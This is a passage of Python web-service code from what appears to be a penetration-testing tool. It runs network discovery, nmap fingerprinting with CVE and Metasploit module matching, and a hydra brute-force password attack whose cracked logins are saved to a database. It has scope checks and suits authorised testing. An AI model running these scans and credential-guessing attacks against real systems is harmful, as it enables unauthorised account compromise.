def abort_scan(job_id: str) -> Job:
    job = JOBS.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="job not found")
    if job.get("status") in ("done", "error", "aborted"):
        return Job(**job)
    job["status"] = "abort_requested"
    job.setdefault("log", []).append("abort requested by operator")
    _update(job)
    return Job(**job)


# statuses that mean "still in flight" — everything else is terminal.
ACTIVE_STATUSES = ("queued", "running", "abort_requested")


def _job_summary(kind: str, job: dict[str, Any]) -> dict[str, Any]:
    """Normalize one job from any store into the monitor's common shape.

    `progress` stays None for job families that never report a percentage: a
    hydra run has no meaningful percentage and showing 0% would read as
    "stalled" when it is actually working.
    """
    raw_progress = job.get("progress")
    return {
        "id": job.get("id"),
        "type": kind,
        "target": job.get("target") or job.get("host"),
        "status": job.get("status", "unknown"),
        "progress": float(raw_progress) if raw_progress is not None else None,
        "message": job.get("message") or "",
        "created": job.get("created"),
        "updated": job.get("updated"),
    }


def _all_jobs(active_only: bool = False) -> list[dict[str, Any]]:
    """Merge every job store, newest first.

    Without this the UI can only rediscover a job from an id it happens to be
    holding in a browser variable, so anything started elsewhere (another tab,
    before a reload, curl) is invisible while it is still running.
    """
    out: list[dict[str, Any]] = []
    # One dict per family because the shapes differ (scan has progress+report,
    # deepattack has per-tool results). Resolved lazily: the toolkit/fuzz stores
    # are declared further down this module.
    stores = (
        ("scan", JOBS),
        ("attack", _attack_jobs),
        ("deepattack", _toolkit_jobs),
        ("fuzz", _fuzz_jobs),
        ("neighbors", _neighbor_jobs),
        ("fingerprint", _fingerprint_jobs),
        ("passattack", _passattack_jobs),
        ("container_fuzz", _cfuzz_jobs),
    )
    for kind, store in stores:
        for job in store.values():
            if active_only and job.get("status") not in ACTIVE_STATUSES:
                continue
            out.append(_job_summary(kind, job))
    out.sort(key=lambda j: j.get("created") or "", reverse=True)
    return out


@router.get("/jobs", response_model=PaginatedJobs)
def list_jobs(
    active: bool = False,
    page: int = 1,
    per_page: int = 20,
    limit: int = 100,
) -> PaginatedJobs:
    """Enumerate every job family (scan / attack / deepattack / fuzz /
    neighbors / fingerprint / passattack).

    Supports cursor-free pagination via `page` + `per_page`. Also accepts the
    legacy `limit` param for backward compatibility (returns first `limit` items).
    """
    everything = _all_jobs()
    jobs = (
        [j for j in everything if j["status"] in ACTIVE_STATUSES]
        if active
        else everything
    )

    # Backward compat: if limit < per_page * 2, use legacy slice behaviour
    if limit < per_page * 2:
        return PaginatedJobs(
            jobs=[Job(**j) for j in jobs[:limit]],
            total=len(everything),
            active=sum(1 for j in everything if j["status"] in ACTIVE_STATUSES),
            page=1,
            per_page=limit,
            pages=1,
        )

    total = len(jobs)
    pages = max(1, (total + per_page - 1) // per_page)
    page = max(1, min(page, pages))
    start = (page - 1) * per_page
    end = start + per_page

    return PaginatedJobs(
        jobs=[Job(**j) for j in jobs[start:end]],
        total=total,
        active=sum(1 for j in everything if j["status"] in ACTIVE_STATUSES),
        page=page,
        per_page=per_page,
        pages=pages,
    )


@router.get("/jobs/{job_id}", response_model=Job)
def get_job(job_id: str) -> Job:
    job = JOBS.get(job_id)
    if job is None:
        for store in (_neighbor_jobs, _fingerprint_jobs, _passattack_jobs):
            if job_id in store:
                job = store[job_id]
                break
    if not job:
        raise HTTPException(status_code=404, detail="job not found")
    return Job(**job)


@router.get("/jobs/{job_id}/stream")
async def stream_job_events(job_id: str) -> StreamingResponse:
    """Server-Sent Events (SSE) stream of job log entries.

    Emits events as the job runs:
    - `event: log   data: {"line": "..."}`
    - `event: progress data: {"pct": 45}`
    - `event: status data: {"status": "running", "stage": "scan"}
    - `event: complete data: {"status": "completed"}`
    - `event: error data: {"error": "..."}

    Clients connect and receive pushed updates instead of polling `/jobs/{id}`.
    """

    async def event_stream() -> AsyncIterator[str]:
        last_log_len = 0
        job = JOBS.get(job_id)
        if not job:
            yield f"event: error\ndata: {json.dumps({'error': 'job not found'})}\n\n"
            return

        # Send initial state
        yield f"event: status\ndata: {json.dumps({'status': job.get('status', 'queued'), 'progress': job.get('progress', 0)})}\n\n"

        while True:
            await asyncio.sleep(1.5)
            job = JOBS.get(job_id)
            if not job:
                yield f"event: error\ndata: {json.dumps({'error': 'job not found'})}\n\n"
                break

            status = job.get("status", "running")
            progress = job.get("progress", 0)

            # Stream new log lines
            log = job.get("log", [])
            if len(log) > last_log_len:
                for line in log[last_log_len:]:
                    yield f"event: log\ndata: {json.dumps({'line': line})}\n\n"
                last_log_len = len(log)

            yield f"event: progress\ndata: {json.dumps({'pct': progress})}\n\n"

            # "done" is the terminal status the scan router writes; the other
            # names are defensive for the historical spellings
            if status in ("done", "completed", "failed", "aborted", "error"):
                yield f"event: complete\ndata: {json.dumps({'status': status})}\n\n"
                break

    return StreamingResponse(
        event_stream(),
        media_type="text/event-stream",
        headers={
            "Cache-Control": "no-cache",
            "Connection": "keep-alive",
            "X-Accel-Buffering": "no",
        },
    )


@router.get("/report/{job_id}", response_model=Report)
def get_report(job_id: str) -> Report:
    job = JOBS.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="job not found")
    report = job.get("report")
    if report is None:
        raise HTTPException(status_code=404, detail="report not ready")
    return report


@router.get("/export/{job_id}")
def export_report(job_id: str, fmt: str = "json") -> dict[str, Any]:
    job = JOBS.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="job not found")
    report = job.get("report")
    if report is None:
        raise HTTPException(status_code=404, detail="report not ready")
    report = Report(**report) if not isinstance(report, Report) else report

    fmt = fmt.lower()
    if fmt == "json":
        content = json.dumps(report.model_dump(), indent=2)
        name = f"h4k-{job_id}.json"
    elif fmt in ("md", "markdown", "txt"):
        content = _report_markdown(report)
        name = f"h4k-{job_id}.md"
    else:
        raise HTTPException(status_code=400, detail="format must be json or md")
    return {
        "job_id": job_id,
        "format": fmt,
        "filename": name,
        "content": content,
    }


@router.get("/neighbors")
def neighbors(cidr: str | None = None) -> dict[str, Any]:
    """Discover hosts on the local network via ARP (arp-scan / arp cache / msf)."""
    msf = _get_msf()
    if msf is None:
        raise HTTPException(status_code=503, detail="msf unavailable")
    if not cidr:
        cidr = "192.168.1.0/24"
    key = cidr
    cache_hit = key in _neighbors_cache
    if not cache_hit:
        finder = NeighborFinder(msf)
        found = finder.discover(cidr)
        _neighbors_cache[key] = NeighborFinder.neighbors_to_dicts(found)
    # Fingerprinted services live in neighbors.db, not in the ARP sweep:
    # merge them onto every response so the Recon table reflects the last
    # fingerprint. The discovery cache stays services-free on purpose.
    try:
        saved_services = _load_neighbor_services()
    except Exception:
        saved_services = {}
    neighbors = []
    for h in _neighbors_cache[key]:
        host = dict(h)
        host["services"] = saved_services.get(host.get("ip", ""), [])
        neighbors.append(host)
    return {"neighbors": neighbors, "cache": cache_hit}


@router.post("/neighbors/scan")
def neighbors_scan(background: BackgroundTasks) -> dict[str, Any]:
    """Start a local-network neighbor discovery job in the background.

    Returns a job_id that can be polled at GET /neighbors/status/{job_id}.
    Discovered hosts are immediately added to the MSF workspace so they
    appear in the network graph without requiring a full port scan.
    """
    msf = _get_msf()
    if msf is None:
        raise HTTPException(status_code=503, detail="msf unavailable")

    job_id = uuid.uuid4().hex[:12]
    job: dict[str, Any] = {
        "id": job_id,
        "status": "running",
        "progress": 0.0,
        "message": "discovering neighbors...",
        "hosts": [],
        "error": None,
        "created": datetime.now(UTC).isoformat(),
    }
    _neighbor_jobs[job_id] = job
    logger.info("[neighbors %s] discovery started", job_id)
    background.add_task(_run_neighbor_discovery, job, msf)
    return {"job_id": job_id, "status": "running"}


def _local_cidr() -> str:
    """The /24 around this container's first global IPv4 address.

    Discovery used to be pinned to 192.168.1.0/24, which misses bridge
    networks (172.x), VPNs and lab subnets. Deriving the subnet keeps the
    button useful anywhere without asking the operator for a CIDR.
    """
    import ipaddress
    import re
    import subprocess

    try:
        proc = subprocess.run(  # nosec B603 B607 - fixed argv, no shell
            ["ip", "-4", "-o", "addr", "show", "scope", "global"],
            capture_output=True,
            text=True,
            timeout=5,
            check=False,
        )
        match = re.search(r"inet (\d+\.\d+\.\d+\.\d+/\d+)", proc.stdout)
        if match:
            net = ipaddress.ip_network(match.group(1), strict=False)
            # A /16 bridge would be 65k ARP probes; /24 is the useful unit.
            return str(ipaddress.ip_network(f"{net.network_address}/24", strict=False))
    except Exception:  # pragma: no cover - platform fallback
        pass
    return "192.168.1.0/24"


def _run_neighbor_discovery(job: dict[str, Any], msf: MsfClient) -> None:
    if job.get("status") == "queued":
        _update(job, status="running", message="discovering neighbors")
    try:
        from services.discovery import NeighborFinder

        finder = NeighborFinder(msf)
        default_cidr = _local_cidr()

        def _progress(msg: str, pct: float) -> None:
            _update(job, message=msg, progress=pct)

        _progress("arp scanning...", 10)
        found = finder.discover(default_cidr)
        _progress("processing results...", 80)

        data = NeighborFinder.neighbors_to_dicts(found)
        job["hosts"] = data

        skipped_out_of_scope = 0
        for h in found:
            ip = h.ip
            if not ip or ":" in ip or len(ip.split(".")) != 4:
                continue
            ok, _reason = _host_in_scope(ip)
            if not ok:
                skipped_out_of_scope += 1
                continue
            _save_neighbor_host(ip, h.mac, h.vendor, h.hostname)

        msg = f"found {len(data)} host(s)"
        if skipped_out_of_scope:
            msg += f" ({skipped_out_of_scope} skipped: outside engagement scope)"
        logger.info("[neighbors %s] %s", job["id"], msg)
        _update(job, status="done", progress=100.0, message=msg)
        _neighbors_cache[default_cidr] = data
    except Exception as exc:
        logger.exception("neighbor discovery failed")
        _update(job, status="error", error=str(exc), message="discovery failed")


def _vendor_to_os(vendor: str | None) -> str | None:
    if not vendor:
        return None
    vendor_lower = vendor.lower()
    if any(x in vendor_lower for x in ("raspberry", "pi")):
        return "Linux"
    if any(x in vendor_lower for x in ("vmware", "virtualbox", "qemu", "xen")):
        return "Linux"
    if any(
        x in vendor_lower
        for x in (
            "cisco",
            "mikrotik",
            "ubiquiti",
            "netgear",
            "tp-link",
            "dlink",
            "asus",
        )
    ):
        return "Linux"
    if any(x in vendor_lower for x in ("microsoft", "windows")):
        return "Windows"
    if any(x in vendor_lower for x in ("apple", "mac")):
        return "macOS"
    return None


@router.get("/neighbors/status/{job_id}")
def neighbors_status(job_id: str) -> dict[str, Any]:
    job = _neighbor_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="neighbor scan job not found")
    return job


@router.get("/neighbors/jobs")
def neighbors_jobs() -> dict[str, Any]:
    """Return all neighbor discovery jobs, newest first."""
    jobs = sorted(
        _neighbor_jobs.values(), key=lambda j: j.get("created") or "", reverse=True
    )
    return {
        "jobs": [
            {
                "id": j["id"],
                "status": j["status"],
                "progress": j.get("progress"),
                "message": j.get("message"),
                "hosts": j.get("hosts", []),
                "created": j.get("created"),
            }
            for j in jobs
        ]
    }


@router.post("/neighbors/fingerprint")
def neighbors_fingerprint(
    req: dict[str, Any] | None = None, background: BackgroundTasks = None  # type: ignore[assignment]
) -> dict[str, Any]:
    """Run an nmap service/version/OS fingerprint scan across all discovered
    neighbor hosts.

    Runs: nmap -sS -sV -O -T4 -Pn -p <common ports> --max-retries 1
    --host-timeout 30s -oX - (service + OS detection).
    Results are stored in the neighbors.db and merged into the graph endpoint.
    Accepts {"ip": "x.x.x.x"} to fingerprint a single host.
    """
    body = req or {}
    full = bool(body.get("full"))
    ip_filter = (body.get("ip") or "").strip() or None
    if ip_filter:
        stored = _load_neighbor_hosts().get(ip_filter, {})
        neighbor_hosts = {ip_filter: {**stored, "ip": ip_filter}}
    else:
        neighbor_hosts = _load_neighbor_hosts()
    if not neighbor_hosts:
        raise HTTPException(
            status_code=400,
            detail="no neighbor hosts found — run discovery first"
            + (f" (no record for {ip_filter})" if ip_filter else ""),
        )

    job_id = uuid.uuid4().hex[:12]
    job: dict[str, Any] = {
        "id": job_id,
        "status": "running",
        "progress": 0.0,
        "message": "preparing fingerprint scan...",
        "results": [],
        "error": None,
        "created": datetime.now(UTC).isoformat(),
    }
    _fingerprint_jobs[job_id] = job
    logger.info("[fingerprint %s] starting: %d host(s)", job_id, len(neighbor_hosts))
    background.add_task(_run_fingerprint, job, list(neighbor_hosts.values()), full)
    return {"job_id": job_id, "status": "running"}


def _run_fingerprint(
    job: dict[str, Any], neighbors: list[dict[str, Any]], full: bool = False
) -> None:
    if job.get("status") == "queued":
        _update(job, status="running", message="fingerprint starting")
    logger.info("_run_fingerprint starting with %d neighbors", len(neighbors))
    try:
        from services.toolkit import ToolkitRunner

        runner = ToolkitRunner(
            progress=lambda msg, pct: _update(job, message=msg, progress=pct)
        )
        ips = [n["ip"] for n in neighbors if n.get("ip")]
        ips = [ip for ip in ips if _host_in_scope(ip)[0]]
        total = len(ips)

        def _tick(msg: str, pct: float) -> None:
            _update(job, message=msg, progress=pct)

        _tick(f"scanning {total} host(s) one by one...", 5)

        all_results: list[dict[str, Any]] = []
        for i, ip in enumerate(ips):
            if job.get("status") == "abort_requested":
                break
            ports = (
                "-p-"
                if full
                else "22,80,443,445,3389,8080,8443,21,23,25,53,110,143,3306,5432,5900,6379,9200"
            )
            argv = [
                "nmap",
                "-sS",
                "-sV",
                "-O",
                "-T4",
                "-Pn",
                ports if full else "-p",
                *([] if full else [ports]),
                "--max-retries",
                "1",
                "--host-timeout",
                "300s" if full else "30s",
                "-oX",
                "-",
                ip,
            ]
            result = runner.run_tool(
                "nmap",
                argv,
                timeout=600 if full else 150,
                internal=True,
                full_output=True,
            )
            logger.info(
                "[fp] %s full=%s status=%s rc=%s stdout=%d stderr=%s",
                ip,
                full,
                result.get("status"),
                result.get("rc"),
                len(result.get("stdout") or ""),
                (result.get("stderr") or "")[:160],
            )
            parsed = (
                _parse_nmap_xml(result["stdout"]) if result["status"] == "ok" else []
            )
            for entry in parsed:
                entry["neighbor_info"] = next(
                    (n for n in neighbors if n.get("ip") == entry["ip"]), {}
                )
            # correlate known vulns per open service while we are here
            for entry in parsed:
                for svc in entry.get("services", []):
                    if svc.get("state") != "open":
                        continue
                    hits = _match_service_vulns(entry["ip"], svc)
                    svc["vulns"] = [
                        {
                            k: v
                            for k, v in h.items()
                            if k in ("kind", "vid", "severity", "detail")
                        }
                        for h in hits
                    ]
                    if hits:
                        _save_service_vulns(
                            entry["ip"], svc["port"], svc.get("proto", "tcp"), hits
                        )
            all_results.extend(parsed)
            job["results"] = all_results
            _tick(f"scanned {i + 1}/{total}: {ip}", 5 + int((i / total) * 85))

        _tick("saving results...", 92)

        for entry in all_results:
            ip = entry.get("ip")
            if not ip:
                continue
            n_info = entry.pop("neighbor_info", {}) or {}
            mac = entry.get("mac") or n_info.get("mac")
            services = entry.get("services", [])
            _save_neighbor_host(
                ip,
                mac,
                entry.get("vendor") or n_info.get("vendor"),
                entry.get("hostname") or n_info.get("hostname"),
                os_guess=entry.get("os"),
            )
            if services:
                _save_neighbor_services(ip, services, complete=full)

        _tick(f"fingerprint complete — {len(all_results)} host(s) with open ports", 100)
        logger.info(
            "[fingerprint %s] complete: %d host(s) open, %d scanned",
            job["id"],
            sum(
                1
                for r in all_results
                if any(s.get("state") == "open" for s in r.get("services", []))
            ),
            len(all_results),
        )
        _update(job, status="done", progress=100.0)
    except Exception as exc:
        logger.exception("fingerprint failed: %s", exc)
        _update(job, status="error", error=str(exc), message="fingerprint failed")


def _parse_nmap_xml(xml_output: str) -> list[dict[str, Any]]:
    import re

    results: list[dict[str, Any]] = []
    host_blocks = re.split(r"<host ", xml_output)
    for block in host_blocks[1:]:
        ip_match = re.search(r'<address addr="([0-9.]+)" addrtype="ipv4"', block)
        mac_match = re.search(r'<address addr="([0-9a-f:]+)" addrtype="mac"', block)
        vendor_match = re.search(r'<vendor name="([^"]+)"', block)
        hostname_match = re.search(r'<hostname name="([^"]+)"', block)
        os_match = re.search(r'<osclass[^>]*osfamily="([^"]+)"', block)

        if not ip_match:
            continue
        ip = ip_match.group(1)
        services: list[dict[str, Any]] = []
        for proto, port, port_block in re.findall(
            r'<port protocol="([^"]+)" portid="([^"]+)">(.*?)</port>', block, re.DOTALL
        ):
            state_match = re.search(r'state state="([^"]+)"', port_block)
            svc_match = re.search(r'service name="([^"]+)"', port_block)
            version_match = re.search(r'version="([^"]+)"', port_block)
            product_match = re.search(r'product="([^"]+)"', port_block)
            services.append(
                {
                    "port": int(port),
                    "proto": proto,
                    "state": state_match.group(1) if state_match else "unknown",
                    "service": svc_match.group(1) if svc_match else None,
                    "version": version_match.group(1) if version_match else None,
                    "product": product_match.group(1) if product_match else None,
                }
            )

        results.append(
            {
                "ip": ip,
                "mac": mac_match.group(1) if mac_match else None,
                "vendor": vendor_match.group(1) if vendor_match else None,
                "hostname": hostname_match.group(1) if hostname_match else None,
                "os": (os_match.group(1) or "").strip() if os_match else None,
                "services": services,
            }
        )
    return results


def _match_service_vulns(ip: str, svc: dict[str, Any]) -> list[dict[str, Any]]:
    """Match a fingerprinted service against the offline CVE db + version leads.

    Returns [{kind, vid, severity, detail}] — `kind` is 'cve' for CVE db hits
    (severity = CVSS) or 'lead' for heuristic outdated/beta-version flags.
    """
    out: list[dict[str, Any]] = []
    banner = " ".join(
        filter(None, (svc.get("service"), svc.get("product"), svc.get("version")))
    )
    if not banner:
        return out

    cve_db = _get_cve_db()
    if cve_db is not None:
        from schemas import Service as SvcSchema

        pseudo = SvcSchema(
            port=svc.get("port") or 0,
            proto=svc.get("proto", "tcp"),
            service=svc.get("service"),
            state=svc.get("state"),
            info=banner,
        )
        version = svc.get("version")
        product = svc.get("product")
        seen: set[str] = set()
        for cve in cve_db.match_service(pseudo, version=version, product=product):
            vid = cve.get("id", "")
            if vid in seen:
                continue
            msf_module = cve.get("msf_module") or ""
            # auxiliary scanner matches (ssh_enumusers etc.) are recon leads,
            # not exploitable findings — leave them out of Likely Vulnerable
            if msf_module.startswith(("auxiliary/", "post/")):
                continue
            seen.add(vid)
            detail = cve.get("title") or cve.get("description") or ""
            if cve.get("msf_module"):
                detail = f"{detail} | msf: {cve['msf_module']}"
            severity = cve.get("severity")
            if not severity:
                cvss = float(cve.get("cvss") or 0.0)
                severity = (
                    "CRITICAL"
                    if cvss >= 9
                    else "HIGH" if cvss >= 7 else "MEDIUM" if cvss >= 4 else "LOW"
                )
            out.append(
                {
                    "kind": "cve",
                    "vid": vid,
                    "severity": float(cve.get("cvss") or 0.0) or None,
                    "detail": f"{severity}: {detail}" if detail else severity,
                }
            )

    from services.vulnleads import analyze_service

    for lead in analyze_service(ip, svc.get("service") or "", banner):
        out.append(
            {
                "kind": "lead",
                "vid": f"{lead.get('product')}@{lead.get('version')}",
                "severity": None,
                "detail": f"{lead.get('level')}: {lead.get('reason')}"
                + (f" (see {lead['cve_link']})" if lead.get("cve_link") else ""),
            }
        )
    return out


@router.get("/neighbors/vulns")
def neighbors_vulns() -> dict[str, Any]:
    """Known vulnerabilities correlated against fingerprinted neighbor services."""
    vulns = _load_neighbor_vulns()
    return {"vulns": vulns, "count": len(vulns)}


# ---- common password attack (opt-in, card-driven) --------------------------
# Bundled wordlists; hydra covers the classic CTF services. This is a credential
# GUESSING attack: it only runs when the operator asks for it, against hosts in
# the current session.

PASSATTACK_SERVICES: dict[str, dict[str, Any]] = {
    "ssh": {"hydra": "ssh", "default_port": 22},
    "ftp": {"hydra": "ftp", "default_port": 21},
    "telnet": {"hydra": "telnet", "default_port": 23},
    "mysql": {"hydra": "mysql", "default_port": 3306},
    "http-basic": {"hydra": "http-get", "default_port": 80, "path": "/"},
    # HTML form login (hydra http-post-form). Needs an explicit form spec:
    # {path, user_field, pass_field, fail} where `fail` is a response marker
    # that is present ONLY on a failed login (e.g. 'name="username"').
    # The operator must supply it — guessing it would fabricate results.
    "http-form": {"hydra": "http-post-form", "default_port": 80},
}


@router.post("/passattack")
def pass_attack(req: dict[str, Any], background: BackgroundTasks) -> dict[str, Any]:
    """OPT-IN: common-password attack (hydra) against one service on one host."""
    host = (req.get("host") or "").strip()
    service = (req.get("service") or "").strip()
    if not host or service not in PASSATTACK_SERVICES:
        raise HTTPException(
            status_code=422,
            detail="host + service required (ssh/ftp/telnet/mysql/http-basic/http-form)",
        )
    form = req.get("form") or {}
    if service == "http-form" and not str(form.get("fail") or ""):
        raise HTTPException(
            status_code=422,
            detail="http-form needs form:{path?, user_field?, pass_field?, fail} — "
            "fail is a response marker present ONLY on a failed login",
        )
    from services import hydra_tuning

    try:
        tune = hydra_tuning.profile(req.get("profile"))
    except hydra_tuning.TuneError as exc:
        raise HTTPException(status_code=422, detail=str(exc)) from exc
    _demand_scope(host)
    msf = _get_msf()
    if msf is None:
        raise HTTPException(status_code=503, detail="msf unavailable")

    job_id = uuid.uuid4().hex[:12]
    job: dict[str, Any] = {
        "id": job_id,
        "host": host,
        "service": service,
        "port": int(req.get("port") or PASSATTACK_SERVICES[service]["default_port"]),
        "profile": tune.name,
        "resume": bool(req.get("resume")),
        "chunks": 0,
        "attempts_done": 0,
        "status": "running",
        "progress": 0.0,
        "message": f"starting {service} password attack on {host}...",
        "found": [],
        "attempts": 0,
        "log": [],
        "error": None,
        "created": datetime.now(UTC).isoformat(),
    }
    _passattack_jobs[job_id] = job
    background.add_task(
        _run_pass_attack,
        job,
        host,
        service,
        job["port"],
        req.get("users"),
        req.get("passwords"),
        req.get("form") if service == "http-form" else None,
        tune.name,
        bool(req.get("resume")),
    )
    return {"job_id": job_id, "status": "running"}


@router.get("/passattack/profiles")
def pass_attack_profiles() -> dict[str, Any]:
    """Hydra tuning profiles (parallel tasks, inter-attempt wait, chunk size)."""
    from services import hydra_tuning

    return hydra_tuning.catalog()


@router.post("/passattack/plan")
def pass_attack_plan(req: dict[str, Any]) -> dict[str, Any]:
    """OFFLINE: chunked hydra plan + checkpoint/resume state (nothing is run)."""
    host = (req.get("host") or "").strip()
    service = (req.get("service") or "").strip()
    if not host or service not in PASSATTACK_SERVICES:
        raise HTTPException(
            status_code=422,
            detail="host + service required (ssh/ftp/telnet/mysql/http-basic/http-form)",
        )
    from services import hydra_tuning

    cfg = PASSATTACK_SERVICES[service]
    try:
        port = int(req.get("port") or cfg["default_port"])
    except (TypeError, ValueError):
        raise HTTPException(status_code=422, detail="port must be an integer") from None
    users = req.get("users")
    passwords = req.get("passwords")
    user_count = (
        len([u for u in users if str(u).strip()])
        if users
        else hydra_tuning.count_lines(_RUNTIME_DATA / "users.txt")
    )
    pass_count = (
        len([p for p in passwords if str(p).strip()])
        if passwords
        else hydra_tuning.count_lines(_RUNTIME_DATA / "passwords.txt")
    )
    try:
        return hydra_tuning.plan(
            base=_RUNTIME_DATA,
            host=host,
            service=service,
            port=port,
            users=user_count,
            passwords=pass_count,
            profile_name=req.get("profile"),
        )
    except hydra_tuning.TuneError as exc:
        raise HTTPException(status_code=422, detail=str(exc)) from exc


def _run_pass_attack(
    job: dict[str, Any],
    host: str,
    service: str,
    port: int,
    users: list[str] | None = None,
    passwords: list[str] | None = None,
    form: dict[str, Any] | None = None,
    tune_profile: str | None = None,
    resume: bool = False,
) -> None:
    if job.get("status") == "queued":
        _update(job, status="running", message="password attack starting")
    logger.info("[passattack %s] %s:%s/%s launched", job["id"], host, port, service)
    import re as _re
    import time as _time

    from services import hydra_tuning
    from services.toolkit import ToolkitRunner

    try:
        tune = hydra_tuning.profile(tune_profile)
    except hydra_tuning.TuneError:
        # The endpoint validates; a direct caller gets the safe default.
        tune = hydra_tuning.profile()
    runner = ToolkitRunner(
        progress=lambda msg, pct: _update(job, message=msg, progress=pct)
    )
    cfg = PASSATTACK_SERVICES[service]

    userlist = str(_RUNTIME_DATA / "users.txt")
    if users:
        with open(userlist + ".run", "w", encoding="utf-8") as fh:
            fh.write("\n".join(str(u) for u in users))
        userlist += ".run"
    n_users = hydra_tuning.count_lines(userlist)

    # A supplied list is chunked for resume; the bundled list keeps the legacy
    # single run when it cannot be read so hydra itself reports the missing
    # wordlist instead of the job silently doing nothing.
    pass_lines: list[str] | None
    if passwords:
        pass_lines = [str(p) for p in passwords if str(p).strip()]
    else:
        pass_lines = hydra_tuning.read_lines(_RUNTIME_DATA / "passwords.txt") or None

    run_dir = hydra_tuning.job_dir(_RUNTIME_DATA, host, service, port)
    if pass_lines is None:
        chunk_lists: list[list[str]] = []
        sources = [str(_RUNTIME_DATA / "passwords.txt")]
        n_pass = 0
    else:
        chunk_lists = hydra_tuning.chunks(pass_lines, tune.chunk_size)
        sources = [
            str(hydra_tuning.job_dir(_RUNTIME_DATA, host, service, port) / name)
            for name in (f"passwords-{i:04d}.txt" for i in range(len(chunk_lists)))
        ]
        n_pass = len(pass_lines)
    total_chunks = len(sources)
    job["attempts"] = n_users * n_pass
    job["profile"] = tune.name
    job["resume"] = bool(resume)
    job["chunks"] = total_chunks

    state = hydra_tuning.new_state(n_users, n_pass, tune, total_chunks)
    skip: set[int] = set()
    if resume and pass_lines is not None:
        saved = hydra_tuning.load_state(run_dir)
        if saved and saved.get("fingerprint") == state["fingerprint"]:
            saved["profile"] = tune.name
            state = saved
            skip = hydra_tuning.completed_chunks(state, total_chunks)
    job["attempts_done"] = int(state.get("attempts_done", 0))

    # no "-o -": hydra treats that as a *file* named "-" and litters the
    # working directory. Without it, hydra prints the hits to stdout, which is
    # what we parse below.
    form_spec = ""
    if service == "http-form":
        form = form or {}
        path = str(form.get("path", "/index.php"))
        user_field = str(form.get("user_field", "username"))
        pass_field = str(form.get("pass_field", "password"))
        fail = str(form.get("fail", ""))
        if not fail:  # endpoint validates first; this is the backstop
            job["error"] = "http-form needs form.fail"
            _update(job, status="error", progress=100.0, message="no fail marker")
            return
        form_spec = f"{path}:{user_field}=^USER^&{pass_field}=^PASS^:{fail}"

    def _argv_for(chunk_path: str) -> list[str]:
        argv = [
            "hydra",
            "-L",
            userlist,
            "-P",
            chunk_path,
            "-t",
            str(tune.tasks),
            "-f",
        ]
        if tune.wait:
            argv += ["-W", str(tune.wait)]
        if service == "http-form":
            argv += ["-s", str(port), host, "http-post-form", form_spec]
        elif service == "http-basic":
            argv += [f"http-get://{host}:{port}{cfg.get('path', '/')}"]
        else:
            argv += [host, cfg["hydra"]]
        return argv

    def _logline(msg: str) -> None:
        job["log"].append(msg)

    creds: list[dict[str, Any]] = []
    seen: set[tuple[str, str, str, int, str]] = set()
    start = _time.time()
    for index, source in enumerate(sources):
        if index in skip:
            _logline(
                f"chunk {index + 1}/{total_chunks} already complete — skipped (resume)"
            )
            continue
        if chunk_lists:
            source = str(hydra_tuning.write_chunk(run_dir, index, chunk_lists[index]))
        attempts = n_users * (len(chunk_lists[index]) if chunk_lists else n_pass)
        argv = _argv_for(source)
        _logline(
            f"$ hydra {' '.join(argv[6:])} (chunk {index + 1}/{total_chunks}, "
            f"{attempts} attempts, profile {tune.name})"
        )
        result = runner.run_tool("hydra", argv, timeout=tune.timeout)
        _logline(
            f"hydra rc={result['rc']} elapsed={result['elapsed']}s"
            + (" (timed out)" if result["timed_out"] else "")
        )
        out = result["stdout"] + "\n" + result["stderr"]

        # hydra success line:
        # [22][ssh] host: 192.168.1.11   login: root   password: secret
        new_hits = 0
        for match_ in _re.findall(
            r"\[\d+\]\[[^\]]+\]\s*host:\s*([\d.]+)\s+login:\s*([^\s]+)\s+password:\s*([^\s]+)",
            out,
        ):
            cred = {
                "host": match_[0],
                "port": port,
                "service": service,
                "user": match_[1],
                "password": match_[2],
            }
            key = (
                cred["host"],
                cred["user"],
                cred["password"],
                cred["port"],
                cred["service"],
            )
            if key in seen:
                continue
            seen.add(key)
            creds.append(cred)
            new_hits += 1

        if chunk_lists:
            hydra_tuning.record_chunk(state, index, attempts, new_hits, total_chunks)
            hydra_tuning.save_state(run_dir, state)
        else:
            state["attempts_done"] = int(state.get("attempts_done", 0)) + attempts
        job["attempts_done"] = int(state.get("attempts_done", 0))
        done = len(state.get("completed", [])) if chunk_lists else index + 1
        _update(
            job,
            progress=min(99.0, round(100 * done / max(1, total_chunks), 1)),
            message=f"chunk {done}/{total_chunks} done ({len(creds)} cred(s))",
        )
        if creds and tune.stop_on_first:
            _logline("first hit found — stopping (profile stops on first success)")
            break

    if chunk_lists:
        if state.get("complete"):
            # Finished runs keep only the (secret-free) checkpoint.
            hydra_tuning.clear_chunks(run_dir)
        else:
            _logline(
                f"resume available: chunks {sorted(skip | set(state['completed']))}"
                f"/{total_chunks} — relaunch with resume=true"
            )
    if chunk_lists and len(skip) == total_chunks:
        _update(
            job,
            status="done",
            progress=100.0,
            message=(
                f"checkpoint complete: {int(state.get('found', 0))} hit(s) recorded "
                "(run without resume to re-test)"
            ),
        )
        return

    if creds:
        conn = _neighbor_db()
        from datetime import UTC as _UTC

        now = datetime.now(_UTC).isoformat()
        for c in creds:
            conn.execute(
                "INSERT OR REPLACE INTO found_creds (host, port, service, user, password, found_at) "
                "VALUES (?, ?, ?, ?, ?, ?)",
                (c["host"], c["port"], c["service"], c["user"], c["password"], now),
            )
        conn.commit()
        conn.close()

    job["found"] = creds
    _update(
        job,
        status="done",
        progress=100.0,
        message=(
            f"found {len(creds)} credential(s)"
            if creds
            else f"no match ({job['attempts']} attempts, {round(_time.time() - start)}s)"
        ),
    )


@router.get("/passattack/targets")
def pass_attack_targets() -> dict[str, Any]:
    """Fingerprinted hosts running a service a common-password attack applies to.

    Only open services whose name matches a hydra-supported service family
    (ssh/ftp/telnet/mysql/http) are listed — the Default-Cred Targets card.
    """
    eligible = {"ssh", "ftp", "telnet", "mysql", "http", "https", "http-alt"}
    conn = _neighbor_db()
    rows = conn.execute(
        "SELECT ip, port, service, version, product FROM discovered_services "
        "WHERE state = 'open' ORDER BY ip, port"
    ).fetchall()
    conn.close()
    cred_host_ports: set[tuple[str, int]] = set()
    with suppress(Exception):
        for c in pass_attack_creds().get("creds", []):
            cred_host_ports.add((c["host"], c["port"]))
    targets: list[dict[str, Any]] = []
    for r in rows:
        service = (r[2] or "").lower()
        # map nmap service names to attackable families
